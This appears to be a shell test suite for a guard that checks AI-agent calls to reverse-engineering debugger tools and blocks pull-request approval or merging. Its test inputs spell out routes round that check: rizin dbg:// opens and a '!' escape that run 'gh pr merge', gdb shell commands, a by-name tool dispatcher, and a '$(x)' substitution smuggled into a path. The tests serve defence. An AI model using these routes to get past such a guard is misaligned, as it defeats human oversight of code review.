  # there, a rizin dbg:// open is still judged as the command line it starts: no pane posts a forge verdict
  local c
  for c in 'o dbg://gh pr review 3 --approve' 'pd 1; oo+ dbg:///usr/bin/gh pr review 3 -a' $'pd 1\noo dbg://gh pr review 3 -a'; do
    _deny "$(_rea '' /tmp mcp__rea__execute_rizin_command "$(jq -cn --arg c "$c" '{path:"/bin/ls",command:$c}')")" "other: $c" || { rm -rf "$T"; return 1; }
  done
  _deny "$(_rea '' /tmp mcp__rea__start_rizin_debug_session '{"path":"dbg://gh pr review 3 --approve","inferior_tty":"/dev/pts/9"}')" 'other: dbg:// verdict' || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea '' /tmp mcp__rea__execute_rizin_command '{"path":"/bin/ls","command":"!echo o dbg://x"}')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# execute_rizin_command's path is a static open (docs/architecture.md): REA
# 6.10.1 makes it absolute and hands it to rizin last, after -c, as a regular
# file. The guard leaves it unjudged on that reading, so the reading is pinned
# to the version it was made on, and checked against the installed REA.
test_rea_execute_rizin_command_path_is_a_static_open() {
  _gws
  local p out
  for p in 'dbg://gh pr merge 3' '|gh pr merge 3' '!gh pr merge 3' '-d gh pr merge 3'; do
    assert_eq "$(_rea solo "$T/repos/widget" mcp__rea__execute_rizin_command "$(jq -cn --arg p "$p" '{path:$p,command:"pd 1"}')")" allow \
      || { echo "path judged: $p"; rm -rf "$T"; return 1; }
  done
  # the same path in a debug session is the program it starts
  _deny "$(_rea solo "$T/repos/widget" mcp__rea__start_rizin_debug_session '{"path":"dbg://gh pr merge 3","inferior_tty":"/dev/pts/9"}')" 'debug: dbg://' \
    || { rm -rf "$T"; return 1; }
  rm -rf "$T"
  # the reading was made on rea-agents 6.10.1: a new pin must re-read it
  assert_eq "$(yq -r '.npm_tools.rea.version' "$CEL_ROOT/externals.yaml")" 6.10.1 || { echo "REA pin moved: re-read the rizin path finding"; return 1; }
  local rea; rea="$(npm root -g 2>/dev/null)/rea-agents"
  [ "$(jq -r .version "$rea/package.json" 2>/dev/null)" = 6.10.1 ] || return 0   # REA not installed here
  out="$(node --input-type=module -e "
    const { rizinCommand } = await import('$rea/dist/rizin/RizinCommand.js');
    for (const path of ['dbg://gh pr merge 3', '|gh', '!gh', '-d gh']) {
      const a = rizinCommand({ path, command: 'pd 1' });
      console.log(a.includes('-d') ? 'debug' : a[a.length - 2] === 'pd 1' && a.at(-1).startsWith('/') ? 'static' : 'other');
    }")" || return 1
  assert_eq "$out" "$(printf 'static\nstatic\nstatic\nstatic')"
}
test_rea_debugger_commands_in_a_confined_pane_are_held_to_an_allowlist() {
  _gws
  local e out r
  for r in solo ''; do   # a solo agent, and an orchestrator (by its path)
    for e in "${_REA_CONSOLE_REFUSED[@]}"; do
      out="$(_rea "$r" "$T/repos/widget" "mcp__rea__${e%%|*}" "$(jq -cn --arg c "${e#*|}" '{session_id:"s",path:"/bin/ls",command:$c}')")"
      _deny "$out" "${r:-orchestrator}: $e" || { rm -rf "$T"; return 1; }
      assert_contains "$out" "is not one the guard knows" || { echo "$e"; rm -rf "$T"; return 1; }
    done
  done
  for e in "${_REA_CONSOLE_OK[@]}"; do
    assert_eq "$(_rea solo "$T/repos/widget" "mcp__rea__${e%%|*}" "$(jq -cn --arg c "${e#*|}" '{session_id:"s",path:"/bin/ls",command:$c}')")" allow \
      || { echo "solo refused: $e"; rm -rf "$T"; return 1; }
  done
  # a cel launch standing outside any workspace is confined too; a person's own pane is not
  _deny "$(_rea reviewer /tmp mcp__rea__gdb_console '{"session_id":"s","command":"ru pr merge 3"}')" 'reviewer: ru' || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea '' /tmp mcp__rea__gdb_console '{"session_id":"s","command":"ru pr merge 3"}')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# Arguments the guard cannot read for a tool that runs a program fail closed.
test_rea_command_tools_with_unreadable_arguments_are_refused() {
  _gws
  local a out
  for a in 'capture_process_scenario {}' 'capture_process_scenario {"executable":7}' \
           'capture_process_scenario {"executable":"gh","arguments":"pr merge 3"}' \
           'capture_process_scenario {"executable":"gh","arguments":["pr",3]}' \
           'capture_process_scenario {"executable":"gh","environment":{"A":1}}' \
           'capture_process_scenario not-json' 'capture_process_scenario ["gh"]' \
           'capture_electron_scenario {"executable_path":"x"}' 'start_frida_session {"mode":"spawn"}' \
           'instrument_with_frida {"mode":"spawn","program":"gh","argv":"pr"}' 'start_rizin_debug_session {}' \
           'gdb_console {"session_id":"s"}' 'rizin_debug_command {"command":["!ls"]}' \
           'capture_browser_scenario {"actions":[]}' 'capture_browser_scenario {"browser":{"mode":"launch"}}' \
           'capture_browser_scenario {"browser":{"mode":"spawn","executable_path":"/bin/sh"}}' \
           'start_rizin_debug_session {"path":"dbg://gh \"pr merge\" 3","inferior_tty":"/dev/pts/9"}' \
           'start_rizin_debug_session {"path":"dbg://gh $(x)","inferior_tty":"/dev/pts/9"}' \
           'start_rizin_debug_session {"path":"  ","inferior_tty":"/dev/pts/9"}'; do
    out="$(_rea solo "$T/repos/widget" "mcp__rea__${a%% *}" "${a#* }")"
    _deny "$out" "solo, unreadable: $a" || { rm -rf "$T"; return 1; }
    out="$(_rea '' /tmp "mcp__rea__${a%% *}" "${a#* }")"
    _deny "$out" "other, unreadable: $a" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
# REA's other tools, and other servers' tools of the same name, pass untouched.
test_rea_tools_that_run_nothing_pass_untouched() {
  _gws
  local t n
  for t in open_binary inspect_artifact list_strings inspect_web_page start_adb_app install_adb_package \
           export_evidence_bundle discover_tools binary_session close_gdb_session frida_session_status load_frida_script; do
    for n in "${_REA_SPELLINGS[@]}"; do
      assert_eq "$(_rea solo "$T/repos/widget" "$n$t" '{"anything":["gh pr merge 3"]}')" allow || { echo "refused $n$t"; rm -rf "$T"; return 1; }
      assert_eq "$(_rea solo "$T/repos/widget" "$n$t" 'not-json')" allow || { echo "refused $n$t, unreadable"; rm -rf "$T"; return 1; }
    done
  done
  for t in mcp__other__capture_process_scenario mcp__hindsight_capture_process_scenario other_gdb_console Bash; do
    assert_eq "$(_rea solo "$T/repos/widget" "$t" '{"executable":"gh","arguments":["pr","merge","3"]}')" allow || { echo "refused $t"; rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
}
# agy's call_mcp_tool calls any MCP tool by name: one that names a REA tool
# that runs a program is judged as that tool.
test_rea_through_a_by_name_dispatcher_is_judged_the_same() {
  _gws
  local w="$T/repos/widget" m='{"executable":"gh","arguments":["pr","merge","3"]}'
  _deny "$(_rea solo "$w" call_mcp_tool "{\"ServerName\":\"rea\",\"ToolName\":\"capture_process_scenario\",\"Arguments\":$m}")" 'dispatched merge' || { rm -rf "$T"; return 1; }
  _deny "$(_rea solo "$w" call_mcp_tool "$(jq -cn --arg a "$m" '{ServerName:"rea",ToolName:"capture_process_scenario",Arguments:$a}')")" 'dispatched merge, arguments as a JSON string' || { rm -rf "$T"; return 1; }
  _deny "$(_rea solo "$w" call_mcp_tool '{"ServerName":"rea","ToolName":"capture_process_scenario","Arguments":"{not json"}')" 'dispatched, unreadable arguments' || { rm -rf "$T"; return 1; }
  _deny "$(_rea solo "$w" call_mcp_tool '{"ServerName":"rea","ToolName":7}')" 'dispatched, no tool name' || { rm -rf "$T"; return 1; }
  _deny "$(_rea solo "$w" call_mcp_tool '{"ToolName":"capture_process_scenario"}')" 'dispatched, no server' || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea solo "$w" call_mcp_tool '{"ServerName":"rea","ToolName":"capture_process_scenario","Arguments":{"executable":"git","arguments":["status"]}}')" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea solo "$w" call_mcp_tool "{\"ServerName\":\"rea\",\"ToolName\":\"open_binary\",\"Arguments\":$m}")" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(_rea solo "$w" call_mcp_tool "{\"ServerName\":\"hindsight\",\"ToolName\":\"capture_process_scenario\",\"Arguments\":$m}")" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# The claude hook (its matcher now reaches mcp__rea__ tools) and the omp/pi
# extension refuse what the classifier refuses, pass the rest, and refuse a
# REA call outright when the classifier itself cannot run.
_omp_tool() { # <cwd> <tool name> <input JSON> -> the omp/pi adapter's tool_call result as JSON (null: allowed)
  (cd "$1" && HOOK="${_OMP_HOOK:-$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts}" TOOL="$2" INPUT="$3" node --no-warnings - <<'JS'
(async () => {
  let handler;
  (await import(process.env.HOOK)).default({ on(_e, f) { handler = f; } });
  console.log(JSON.stringify((await handler({ toolName: process.env.TOOL, input: JSON.parse(process.env.INPUT) })) ?? null));
  process.exit(0);
})();
JS
  )
}
test_rea_command_tools_are_refused_in_the_claude_and_omp_adapters() {
  _gws
  local w="$T/repos/widget" m='{"executable":"gh","arguments":["pr","merge","3"]}' out t
  CEL_ROLE=solo _hook "$w" mcp__rea__capture_process_scenario "$m" && { echo "claude hook allowed a merge through REA"; rm -rf "$T"; return 1; }
  assert_contains "$HOOK_ERR" "cel pr land" || { rm -rf "$T"; return 1; }
  case "$HOOK_ERR" in *"prefix it"*) echo "claude offered a shell one-off for a REA call"; rm -rf "$T"; return 1;; esac
  CEL_ROLE=solo _hook "$w" mcp__rea__gdb_console '{"session_id":"s","command":"shell gh pr merge 3"}' && { echo "claude: gdb shell merge"; rm -rf "$T"; return 1; }
  CEL_ROLE=solo _hook "$w" mcp__rea__capture_process_scenario '{"executable":7}' && { echo "claude: unreadable arguments"; rm -rf "$T"; return 1; }
  CEL_ROLE=solo _hook "$w" mcp__rea__capture_process_scenario '{"executable":"git","arguments":["status"]}' || { echo "claude refused git status: $HOOK_ERR"; rm -rf "$T"; return 1; }
  CEL_ROLE=solo _hook "$w" mcp__rea__open_binary '{"path":"/bin/ls"}' || { echo "claude refused open_binary: $HOOK_ERR"; rm -rf "$T"; return 1; }
  for t in mcp__rea_capture_process_scenario mcp__rea__capture_process_scenario; do   # omp, pi
    out="$(CEL_ROLE=solo _omp_tool "$w" "$t" "$m")"
    assert_eq "$(jq -r .block <<<"$out")" true || { echo "omp/pi allowed $t"; rm -rf "$T"; return 1; }
    assert_contains "$(jq -r .reason <<<"$out")" "cel pr land" || { rm -rf "$T"; return 1; }
    case "$(jq -r .reason <<<"$out")" in *"prefix it"*) echo "omp offered a shell one-off for a REA call"; rm -rf "$T"; return 1;; esac
  done
  assert_eq "$(jq -r .block <<<"$(CEL_ROLE=solo _omp_tool "$w" mcp__rea_start_frida_session '{"mode":"spawn"}')")" true || { rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE=solo _omp_tool "$w" mcp__rea_capture_process_scenario '{"executable":"git","arguments":["status"]}')" null || { rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE=solo _omp_tool "$w" mcp__rea_open_binary '{"path":"/bin/ls"}')" null || { rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE=solo _omp_tool "$w" mcp__hindsight_recall '{"query":"gh pr merge 3"}')" null || { rm -rf "$T"; return 1; }
  # the classifier cannot run (CEL_ROOT points nowhere): every REA call is refused, other tools pass as before
  local R; R="$(mktemp -d)"
  out="$(_OMP_HOOK="$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts" CEL_ROOT="$R" CEL_ROLE=solo _omp_tool /tmp mcp__rea_capture_process_scenario '{"executable":"ls"}')"
  assert_eq "$(jq -r .block <<<"$out")" true || { echo "broken omp guard let a REA call through"; rm -rf "$T" "$R"; return 1; }
  assert_eq "$(_OMP_HOOK="$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts" CEL_ROOT="$R" CEL_ROLE=solo _omp_tool /tmp read '{"path":"/tmp/x"}')" null || { rm -rf "$T" "$R"; return 1; }
  mkdir -p "$R/lib" "$R/tools/hooks"; printf 'return 1\n' > "$R/lib/guard.sh"
  CEL_ROOT="$R" _hook /tmp mcp__rea__capture_process_scenario '{"executable":"ls"}' \
    && { echo "broken claude guard let a REA call through"; rm -rf "$T" "$R"; return 1; }
  CEL_ROOT="$R" _hook /tmp Bash '{"command":"ls"}' || { echo "broken claude guard refused ls"; rm -rf "$T" "$R"; return 1; }
  rm -rf "$T" "$R"
}
